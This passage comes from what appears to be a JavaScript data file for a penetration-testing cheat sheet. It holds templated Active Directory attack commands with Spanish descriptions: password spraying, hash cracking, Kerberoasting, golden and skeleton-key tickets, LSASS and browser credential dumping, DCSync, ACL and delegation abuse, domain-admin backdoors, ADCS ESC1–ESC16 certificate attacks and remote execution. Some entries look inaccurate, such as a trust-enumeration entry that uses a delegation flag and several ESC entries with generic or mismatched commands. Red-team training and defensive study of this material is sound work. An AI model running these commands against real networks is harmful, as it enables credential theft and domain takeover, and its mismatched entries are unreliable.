        category: "Password Attacks",
        title: "NetExec: Password Spray (SMB)",
        description: "Password spray contra SMB con una contraseña o lista.",
        command: "nxc smb {fqdn} -u users.txt -p '{password}' --continue-on-success"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "NetExec: Password Spray (WinRM)",
        description: "Password spray contra WinRM.",
        command: "nxc winrm {fqdn} -u users.txt -p '{password}' --continue-on-success"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "Hashcat: Crack NTLMv2",
        description: "Crackear hashes NTLMv2 capturados con Responder.",
        command: "hashcat -m 5600 hashes.ntlmv2 /usr/share/wordlists/rockyou.txt --force"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "Hashcat: Crack AS-REP Roast",
        description: "Crackear hashes AS-REP (modo 18200).",
        command: "hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt --force"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "Hashcat: Crack Kerberoast TGS",
        description: "Crackear hashes TGS de Kerberoasting (modo 13100).",
        command: "hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt --force"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "Hashcat: Crack NTLM",
        description: "Crackear hashes NTLM puros del SAM/NTDS.",
        command: "hashcat -m 1000 hashes.ntlm /usr/share/wordlists/rockyou.txt --force"
    },
    {
        os: "linux",
        category: "Password Attacks",
        title: "John: Crack Kerberoast TGS",
        description: "Crackear hashes Kerberoast con John The Ripper.",
        command: "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.kerberoast"
    },

    // ==========================================
    // LINUX - CROSS-TRUST & FOREST ATTACKS
    // ==========================================
    {
        os: "linux",
        category: "Trust Attacks",
        title: "Impacket: raiseChild (Child-to-Parent Escalation)",
        description: "Escalar de dominio hijo a dominio raíz del bosque via SID History.",
        command: "impacket-raiseChild -target-exec {parent_dc_ip} {child_domain}/Administrator:{password}"
    },
    {
        os: "linux",
        category: "Trust Attacks",
        title: "Impacket: ticketer (Inter-Forest Trust Ticket)",
        description: "Forjar un ticket de confianza entre bosques usando el Trust Key.",
        command: "impacket-ticketer -nthash {trust_key_hash} -domain-sid {source_domain_sid} -domain {source_domain} -extra-sid {target_domain_enterprise_admins_sid} Administrator"
    },
    {
        os: "linux",
        category: "Trust Attacks",
        title: "NetExec: Enum Domain Trusts",
        description: "Enumerar las confianzas del dominio con NetExec.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --trusted-for-delegation"
    },

    // ==========================================
    // WINDOWS - ENUMERATION
    // ==========================================
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainUser",
        description: "Enumerar todos los usuarios del dominio con sus atributos clave.",
        command: "Get-DomainUser -Domain {domain} | select samaccountname, description, memberof, pwdlastset"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainUser (Buscar contraseñas en descripción)",
        description: "Buscar usuarios con contraseñas almacenadas en el campo descripción.",
        command: "Get-DomainUser -Domain {domain} | Where-Object {$_.description -ne $null} | select samaccountname, description"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainGroup",
        description: "Enumerar grupos del dominio y sus miembros.",
        command: "Get-DomainGroup -Domain {domain} | select name\nGet-DomainGroupMember -Identity 'Domain Admins' -Recurse"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainComputer",
        description: "Enumerar equipos del dominio con información relevante.",
        command: "Get-DomainComputer -Domain {domain} | select name, dnshostname, operatingsystem, lastlogondate"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainController",
        description: "Obtener los Domain Controllers del dominio.",
        command: "Get-DomainController -Domain {domain}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Find-LocalAdminAccess",
        description: "Encontrar equipos del dominio donde el usuario actual tiene acceso de administrador local.",
        command: "Find-LocalAdminAccess -Verbose"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Find-DomainLocalGroupMember",
        description: "Buscar membresías en grupos locales (ej. Administradores) en todos los equipos del dominio.",
        command: "Find-DomainLocalGroupMember -GroupName 'Administrators'"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainObjectACL",
        description: "Ver las ACLs aplicadas a un objeto del dominio con resolución de GUIDs.",
        command: "Get-DomainObjectACL -Identity '{target_user}' -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match 'GenericWrite|GenericAll|WriteDacl|WriteOwner|ForceChangePassword'}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Find-InterestingACL (Recurso propio)",
        description: "Buscar ACLs interesantes sobre objetos donde el usuario actual tiene permisos peligrosos.",
        command: "Find-InterestingDomainAcl -ResolveGUIDs | ? {$_.IdentityReferenceName -match '{user}'}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainTrust",
        description: "Enumerar las confianzas del dominio actual.",
        command: "Get-DomainTrust\nGet-DomainTrust -Domain {domain}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-DomainGPO",
        description: "Enumerar las GPOs del dominio.",
        command: "Get-DomainGPO | select displayname, gpcfilesyspath"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Find-DomainUserLocation (Caza de usuarios)",
        description: "Buscar en qué equipos están conectados usuarios con privilegios altos.",
        command: "Find-DomainUserLocation -UserGroupIdentity 'Domain Admins' -Verbose"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Get-NetShare",
        description: "Enumerar recursos compartidos en un equipo específico.",
        command: "Get-NetShare -ComputerName {fqdn}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "PowerView: Invoke-ShareFinder",
        description: "Buscar recursos compartidos accesibles por el usuario actual en todo el dominio.",
        command: "Invoke-ShareFinder -CheckShareAccess -Verbose"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "SharpHound: Ingestor (All)",
        description: "Recolectar todos los datos del dominio para BloodHound.",
        command: ".\\SharpHound.exe -c All -d {domain} --outputdirectory C:\\Temp\\"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "SharpHound: Ingestor (Stealth)",
        description: "Recolectar datos de BloodHound en modo sigiloso (menos ruido).",
        command: ".\\SharpHound.exe -c DCOnly --stealth -d {domain}"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "LDAP: Enum via .NET (ADSI)",
        description: "Consultar LDAP directamente desde PowerShell con ADSI.",
        command: "$searcher = [adsisearcher]'(objectClass=user)'\n$searcher.FindAll() | ForEach-Object { $_.Properties['samaccountname'] }"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "net commands: Domain Admins",
        description: "Ver los miembros del grupo Domain Admins con comandos nativos.",
        command: "net group 'Domain Admins' /domain"
    },
    {
        os: "windows",
        category: "Enumeration",
        title: "nltest: Domain Trusts",
        description: "Enumerar confianzas de dominio con nltest.",
        command: "nltest /domain_trusts /all_trusts"
    },

    // ==========================================
    // WINDOWS - KERBEROS ATTACKS
    // ==========================================
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: AS-REP Roasting",
        description: "Realizar AS-REP Roasting para obtener hashes de usuarios sin preautenticación.",
        command: ".\\Rubeus.exe asreproast /format:hashcat /outfile:hashes.txt"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Kerberoasting",
        description: "Extraer tickets TGS de cuentas de servicio para crackear offline.",
        command: ".\\Rubeus.exe kerberoast /outfile:hashes.txt /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Kerberoasting (RC4 Downgrade)",
        description: "Forzar cifrado RC4 en los TGS para facilitar el cracking (downgrade de AES a RC4).",
        command: ".\\Rubeus.exe kerberoast /tgtdeleg /rc4opsec /outfile:hashes.txt"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Pass-The-Ticket",
        description: "Inyectar un ticket .kirbi en la sesión actual de Kerberos.",
        command: ".\\Rubeus.exe ptt /ticket:ticket.kirbi"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Pass-The-Ticket (Base64)",
        description: "Inyectar un ticket en formato Base64 directamente.",
        command: ".\\Rubeus.exe ptt /ticket:{base64_ticket}"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Dump Tickets (Current Session)",
        description: "Volcar todos los tickets de Kerberos de la sesión actual.",
        command: ".\\Rubeus.exe dump /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Dump Tickets (LUID Específico)",
        description: "Volcar tickets de una sesión LUID específica (requiere admin).",
        command: ".\\Rubeus.exe dump /luid:{luid} /service:krbtgt /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Overpass-The-Hash (NTLM → Kerberos TGT)",
        description: "Usar un hash NTLM para solicitar un TGT de Kerberos (Overpass-The-Hash).",
        command: ".\\Rubeus.exe asktgt /user:{user} /rc4:{hash} /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: S4U2Self (Constrained Delegation)",
        description: "Abusar de Constrained Delegation via S4U2Self para impersonar a otro usuario.",
        command: ".\\Rubeus.exe s4u /user:{service_user} /rc4:{hash} /impersonateuser:Administrator /msdsspn:'cifs/{target_fqdn}' /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Golden Ticket",
        description: "Forjar un Golden Ticket usando el hash de krbtgt.",
        command: ".\\Rubeus.exe golden /rc4:{krbtgt_hash} /domain:{domain} /sid:{domain_sid} /user:Administrator /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Silver Ticket",
        description: "Forjar un Silver Ticket para acceder a un servicio específico.",
        command: ".\\Rubeus.exe silver /rc4:{service_hash} /domain:{domain} /sid:{domain_sid} /user:Administrator /service:cifs/{target_fqdn} /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Tgtdeleg (Obtener TGT usable)",
        description: "Extraer un TGT usable a través de delegación sin restricciones.",
        command: ".\\Rubeus.exe tgtdeleg /target:cifs/{dc_fqdn}"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Monitor (Captura continua de tickets)",
        description: "Monitorear continuamente la aparición de nuevos TGTs en el sistema.",
        command: ".\\Rubeus.exe monitor /interval:5 /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: Harvest (Unconstrained Delegation)",
        description: "Capturar TGTs de usuarios que se conectan a un equipo con delegación sin restricciones.",
        command: ".\\Rubeus.exe harvest /interval:30"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Rubeus: RBCD (S4U para RBCD)",
        description: "Abusar de Resource-Based Constrained Delegation con Rubeus.",
        command: ".\\Rubeus.exe s4u /user:'ATTACKER$' /rc4:{attacker_computer_hash} /impersonateuser:Administrator /msdsspn:'cifs/{target_fqdn}' /nowrap"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Mimikatz: Pass-The-Ticket (Inject .kirbi)",
        description: "Inyectar un ticket .kirbi en la sesión actual con Mimikatz.",
        command: "kerberos::ptt ticket.kirbi"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Mimikatz: Golden Ticket",
        description: "Crear y usar un Golden Ticket con Mimikatz.",
        command: "privilege::debug\nkerberos::golden /user:Administrator /domain:{domain} /sid:{domain_sid} /krbtgt:{krbtgt_hash} /ticket:golden.kirbi"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "Mimikatz: Silver Ticket",
        description: "Crear un Silver Ticket para un servicio específico con Mimikatz.",
        command: "kerberos::golden /user:Administrator /domain:{domain} /sid:{domain_sid} /target:{service_fqdn} /service:cifs /rc4:{service_hash} /ticket:silver.kirbi"
    },
    {
        os: "windows",
        category: "Kerberos",
        title: "klist: Ver Tickets Actuales",
        description: "Listar los tickets de Kerberos de la sesión actual (comando nativo de Windows).",
        command: "klist"
    },

    // ==========================================
    // WINDOWS - CREDENTIAL DUMPING
    // ==========================================
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: sekurlsa::logonpasswords",
        description: "Extraer credenciales en texto plano, hashes y tickets de la memoria LSASS.",
        command: "privilege::debug\nsekurlsa::logonpasswords"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: sekurlsa::wdigest",
        description: "Extraer credenciales WDigest en texto plano (efectivo en sistemas sin parche).",
        command: "privilege::debug\nsekurlsa::wdigest"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: sekurlsa::ekeys",
        description: "Extraer claves Kerberos AES y RC4 de la memoria.",
        command: "privilege::debug\nsekurlsa::ekeys"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: sekurlsa::tickets",
        description: "Listar y exportar tickets de Kerberos de la memoria.",
        command: "privilege::debug\nsekurlsa::tickets /export"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: lsadump::sam",
        description: "Volcar la base de datos SAM (hashes de cuentas locales).",
        command: "privilege::debug\ntoken::elevate\nlsadump::sam"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: lsadump::secrets",
        description: "Volcar los secretos LSA (contraseñas de servicios, cuentas de máquina).",
        command: "privilege::debug\ntoken::elevate\nlsadump::secrets"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: lsadump::dcsync",
        description: "Extraer el hash de un usuario específico via DCSync (requiere DA o permisos de replicación).",
        command: "lsadump::dcsync /domain:{domain} /user:{user}"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: lsadump::dcsync (krbtgt)",
        description: "Extraer el hash de krbtgt para forjar Golden Tickets.",
        command: "lsadump::dcsync /domain:{domain} /user:krbtgt"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: lsadump::lsa /patch",
        description: "Volcar hashes del DC parcheando el proceso LSA (alternativa a dcsync).",
        command: "privilege::debug\nlsadump::lsa /patch"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: dpapi::chrome",
        description: "Extraer credenciales almacenadas en Google Chrome (DPAPI).",
        command: "privilege::debug\ndpapi::chrome /in:\"%LocalAppData%\\Google\\Chrome\\User Data\\Default\\Login Data\" /unprotect"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: vault::cred",
        description: "Extraer credenciales del Credential Manager de Windows.",
        command: "privilege::debug\nvault::cred /patch"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Mimikatz: Pass-The-Hash",
        description: "Usar un hash NTLM para crear una sesión autenticada (PTH).",
        command: "privilege::debug\nsekurlsa::pth /user:{user} /domain:{domain} /ntlm:{hash} /run:cmd.exe"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "Reg Save: Dump SAM/SYSTEM/SECURITY offline",
        description: "Guardar hive del registro para extraer hashes offline con secretsdump.",
        command: "reg save HKLM\\SAM sam.hive\nreg save HKLM\\SYSTEM system.hive\nreg save HKLM\\SECURITY security.hive"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "comsvcs.dll: LSASS Dump",
        description: "Crear un dump de LSASS usando comsvcs.dll (nativo de Windows, evasion).",
        command: "tasklist | findstr lsass\nrundll32 C:\\Windows\\System32\\comsvcs.dll MiniDump {lsass_pid} lsass.dmp full"
    },
    {
        os: "windows",
        category: "Credential Dumping",
        title: "SharpDump: LSASS Dump comprimido",
        description: "Crear dump comprimido de LSASS con SharpDump.",
        command: ".\\SharpDump.exe"
    },

    // ==========================================
    // WINDOWS - ACL ABUSE
    // ==========================================
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Add-DomainObjectACL (DCSync Rights)",
        description: "Conceder permisos de DCSync a un usuario usando Add-DomainObjectACL.",
        command: "Add-DomainObjectACL -TargetIdentity 'DC={domain_part1},DC={domain_part2}' -PrincipalIdentity '{user}' -Rights DCSync -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Add-DomainObjectACL (GenericAll)",
        description: "Conceder GenericAll sobre un objeto del dominio.",
        command: "Add-DomainObjectACL -TargetIdentity '{target_user}' -PrincipalIdentity '{user}' -Rights All -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Set-DomainUserPassword",
        description: "Cambiar la contraseña de un usuario abusando de ForceChangePassword.",
        command: "$pass = ConvertTo-SecureString 'NewP@ssword123' -AsPlainText -Force\nSet-DomainUserPassword -Identity '{target_user}' -AccountPassword $pass -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Add-DomainGroupMember",
        description: "Añadir un usuario a un grupo del dominio abusando de GenericWrite.",
        command: "Add-DomainGroupMember -Identity 'Domain Admins' -Members '{user}' -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Set-DomainObject (Set SPN para Kerberoasting)",
        description: "Añadir un SPN a un usuario para realizar Targeted Kerberoasting.",
        command: "Set-DomainObject -Identity '{target_user}' -Set @{serviceprincipalname='fake/spn.{domain}'} -Verbose"
    },
    {
        os: "windows",
        category: "ACL Abuse",
        title: "PowerView: Set-DomainObjectOwner",
        description: "Cambiar el propietario de un objeto del dominio (abuso de WriteOwner).",
        command: "Set-DomainObjectOwner -Identity '{target_user}' -OwnerIdentity '{user}' -Verbose"
    },

    // ==========================================
    // WINDOWS - DELEGATION ATTACKS
    // ==========================================
    {
        os: "windows",
        category: "Delegation Attacks",
        title: "PowerView: Enum Unconstrained Delegation",
        description: "Enumerar equipos con Delegación Sin Restricciones.",
        command: "Get-DomainComputer -Unconstrained | select name, dnshostname"
    },
    {
        os: "windows",
        category: "Delegation Attacks",
        title: "PowerView: Enum Constrained Delegation",
        description: "Enumerar cuentas con Delegación Restringida configurada.",
        command: "Get-DomainUser -TrustedToAuth | select samaccountname, msds-allowedtodelegateto\nGet-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto"
    },
    {
        os: "windows",
        category: "Delegation Attacks",
        title: "PowerView: Enum RBCD",
        description: "Buscar equipos con msDS-AllowedToActOnBehalfOfOtherIdentity configurado (RBCD).",
        command: "Get-DomainComputer | ? {$_.'msds-allowedtoactonbehalfofotheridentity' -ne $null} | select name"
    },
    {
        os: "windows",
        category: "Delegation Attacks",
        title: "PowerMad: Add-MachineAccount (RBCD Prep)",
        description: "Crear una cuenta de equipo en el dominio para preparar el ataque RBCD.",
        command: "Import-Module .\\Powermad.ps1\nNew-MachineAccount -MachineAccount 'ATTACKER' -Password (ConvertTo-SecureString 'P@ssword123' -AsPlainText -Force)"
    },
    {
        os: "windows",
        category: "Delegation Attacks",
        title: "PowerView: Set RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity)",
        description: "Configurar RBCD en el equipo objetivo para que confíe en nuestra cuenta controlada.",
        command: "$ComputerSid = Get-DomainComputer -Identity 'ATTACKER' -Properties ObjectSid | Select -Expand ObjectSid\n$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList \"O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))\"\n$SDBytes = New-Object byte[] ($SD.BinaryLength)\n$SD.GetBinaryForm($SDBytes, 0)\nGet-DomainComputer -Identity '{target_computer}' | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}"
    },

    // ==========================================
    // WINDOWS - PERSISTENCE
    // ==========================================
    {
        os: "windows",
        category: "Persistence",
        title: "Mimikatz: Skeleton Key",
        description: "Inyectar una contraseña maestra en el DC que permite autenticarse como cualquier usuario.",
        command: "privilege::debug\nmisc::skeleton"
    },
    {
        os: "windows",
        category: "Persistence",
        title: "PowerView: Add-DomainGroupMember (Backdoor DA)",
        description: "Añadir un usuario controlado al grupo Domain Admins como backdoor.",
        command: "Add-DomainGroupMember -Identity 'Domain Admins' -Members '{backdoor_user}' -Verbose"
    },
    {
        os: "windows",
        category: "Persistence",
        title: "Mimikatz: Golden Ticket Persistence",
        description: "Crear un Golden Ticket persistente con vida de 10 años.",
        command: "kerberos::golden /user:Administrator /domain:{domain} /sid:{domain_sid} /krbtgt:{krbtgt_hash} /endin:87600 /renewmax:262800 /ticket:golden_persistent.kirbi"
    },
    {
        os: "windows",
        category: "Persistence",
        title: "PowerView: AdminSDHolder Backdoor",
        description: "Añadir permisos de control total sobre AdminSDHolder para persistencia en cuentas privilegiadas.",
        command: "Add-DomainObjectACL -TargetIdentity 'CN=AdminSDHolder,CN=System,DC={domain_part1},DC={domain_part2}' -PrincipalIdentity '{backdoor_user}' -Rights All -Verbose"
    },
    {
        os: "windows",
        category: "Persistence",
        title: "DSInternals: Set DSRM Password",
        description: "Establecer/sincronizar la contraseña DSRM para acceso offline al DC.",
        command: "Set-DsrmAccountPassword -SamAccountName Administrator -NewPassword (ConvertTo-SecureString 'P@ssword123' -AsPlainText -Force) -Verbose"
    },

    // ==========================================
    // WINDOWS - ADCS ATTACKS
    // ==========================================
    {
        os: "windows",
        category: "ADCS Attacks",
        title: "Certify: Enum Vulnerable Templates",
        description: "Enumerar plantillas de certificado vulnerables en el entorno.",
        command: ".\\Certify.exe find /vulnerable"
    },
    {
        os: "windows",
        category: "ADCS Attacks",
        title: "Certify: Request Cert (ESC1)",
        description: "Solicitar un certificado abusando de ESC1 para impersonar a otro usuario.",
        command: ".\\Certify.exe request /ca:{ca_fqdn}\\{ca_name} /template:{template_name} /altname:administrator"
    },
    {
        os: "windows",
        category: "ADCS Attacks",
        title: "Rubeus: Authenticate with Certificate (PKINIT)",
        description: "Usar un certificado PFX para obtener un TGT via PKINIT con Rubeus.",
        command: ".\\Rubeus.exe asktgt /user:administrator /certificate:{cert_base64} /password:{pfx_password} /nowrap"
    },

    // ==========================================
    // WINDOWS - LATERAL MOVEMENT
    // ==========================================
    {
        os: "windows",
        category: "Lateral Movement",
        title: "Invoke-Command (WinRM remoto)",
        description: "Ejecutar comandos en una máquina remota via WinRM (PowerShell Remoting).",
        command: "Invoke-Command -ComputerName {fqdn} -ScriptBlock { whoami } -Credential (Get-Credential)"
    },
    {
        os: "windows",
        category: "Lateral Movement",
        title: "Enter-PSSession (Sesión Interactiva WinRM)",
        description: "Abrir una sesión interactiva PowerShell remota via WinRM.",
        command: "Enter-PSSession -ComputerName {fqdn} -Credential (Get-Credential)"
    },
    {
        os: "windows",
        category: "Lateral Movement",
        title: "SC: Crear Servicio Remoto",
        description: "Crear y ejecutar un servicio en un host remoto para movimiento lateral.",
        command: "sc.exe \\\\{fqdn} create backdoor binpath= \"cmd.exe /c whoami > C:\\output.txt\"\nsc.exe \\\\{fqdn} start backdoor"
    },
    {
        os: "windows",
        category: "Lateral Movement",
        title: "WMI: Ejecución Remota",
        description: "Ejecutar comandos remotamente via WMI.",
        command: "wmic /node:{fqdn} /user:{domain}\\{user} /password:{password} process call create 'cmd.exe /c whoami > C:\\output.txt'"
    },
    {
        os: "windows",
        category: "Lateral Movement",
        title: "Scheduled Task: Lateral Movement",
        description: "Crear una tarea programada en un host remoto para ejecución.",
        command: "schtasks /create /s {fqdn} /u {user} /p {password} /sc once /st 00:00 /tn backdoor /tr \"cmd.exe /c whoami > C:\\output.txt\"\nschtasks /run /s {fqdn} /tn backdoor"
    }
,

    // ==========================================
    // ADCS & CERTIPY (ESC1 - ESC16)
    // ==========================================
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC1 (Enrollee-Supplied SAN)",
        description: "Solicitar certificado suplantando a un usuario con privilegios (ej. administrator) mediante un SAN.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -upn 'administrator@{domain}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC2 (Any Purpose)",
        description: "Plantilla Any Purpose. Solicitar un certificado para cualquier uso.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC3 (Enrollment Agent) Step 1",
        description: "Solicitar certificado de Enrollment Agent.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC3 (Enrollment Agent) Step 2",
        description: "Usar el certificado de Enrollment Agent para solicitar uno en nombre del Admin.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -on-behalf-of 'domain\\administrator' -pfx '{user}.pfx' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC4 (Template Write Privileges)",
        description: "Modificar plantilla vulnerable (WriteDacl/WriteOwner/GenericAll), hacerla vulnerable a ESC1 y solicitar cert.",
        command: "certipy template -u '{user}@{domain}' -p '{password}' -template '{template_name}' -save-old -dc-ip {fqdn}\ncertipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -upn 'administrator@{domain}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC5 (PKI Object Write Privs)",
        description: "Control sobre el objeto CA en AD. Muy similar a ESC4 en concepto.",
        command: "certipy ca -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC6 (EDITF_ATTRIBUTESUBJECTALTNAME2)",
        description: "El CA permite especificar SAN en cualquier petición, ignorando la configuración de la plantilla.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template 'User' -upn 'administrator@{domain}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC7 (ManageCA / ManageCertificates)",
        description: "Añadirse como Officer, habilitar plantilla SubCA y forzar la emisión de la solicitud denegada.",
        command: "certipy ca -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -add-officer '{user}' -dc-ip {fqdn}\ncertipy ca -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -enable-template 'SubCA' -dc-ip {fqdn}\ncertipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template 'SubCA' -upn 'administrator@{domain}' -dc-ip {fqdn}\ncertipy ca -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -issue-request {req_id} -dc-ip {fqdn}\ncertipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -retrieve {req_id} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC8 (NTLM Relay to HTTP)",
        description: "Relayar autenticación NTLM a la interfaz web (HTTP) de ADCS para solicitar certificado del DC.",
        command: "certipy relay -ca {ca_fqdn} -template DomainController"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC9 / ESC10 (Weak Mapping / Strong Binding)",
        description: "Ataques de mapeo débil de certificados que evaden la protección Strong Binding (requiere cambiar el UPN).",
        command: "certipy account update -u '{user}@{domain}' -p '{password}' -user '{user}' -upn 'administrator@{domain}' -dc-ip {fqdn}\ncertipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC11 (NTLM Relay to ICPR / RPC)",
        description: "Relayar NTLM al servicio RPC de ADCS (ICPR) si carece de protección RPC_C_AUTHN_LEVEL_PKT_PRIVACY.",
        command: "certipy relay -ca {ca_fqdn} -template DomainController -target-rpc"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC12 (Shell to ADCS / YubiHSM)",
        description: "Recolección y abuso si se obtiene shell en el CA que usa un HSM (requiere pasos manuales adicionales).",
        command: "certipy ca -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -dc-ip {fqdn} -backup"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC13 (OID Group Link)",
        description: "Explotar políticas de emisión (Issuance Policies) que enlazan un OID a un grupo privilegiado.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC14 (Weak Explicit Mapping)",
        description: "Explotar mapeo explícito vulnerable en el atributo altSecurityIdentities.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC15 (EKU disablement)",
        description: "Emitir un certificado con la extensión EKU desactivada para autenticación sin restricciones.",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC16 (NDES via Web Enrollment)",
        description: "Explotar configuraciones débiles en Network Device Enrollment Service (NDES).",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },

    // ==========================================
    // ACL ABUSE (HTB COMMONS)
    // ==========================================
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: ForceChangePassword",
        description: "Abuso de GenericAll / GenericWrite / ForceChangePassword sobre un usuario.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set password '{target_user}' 'NewP@ssword123'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
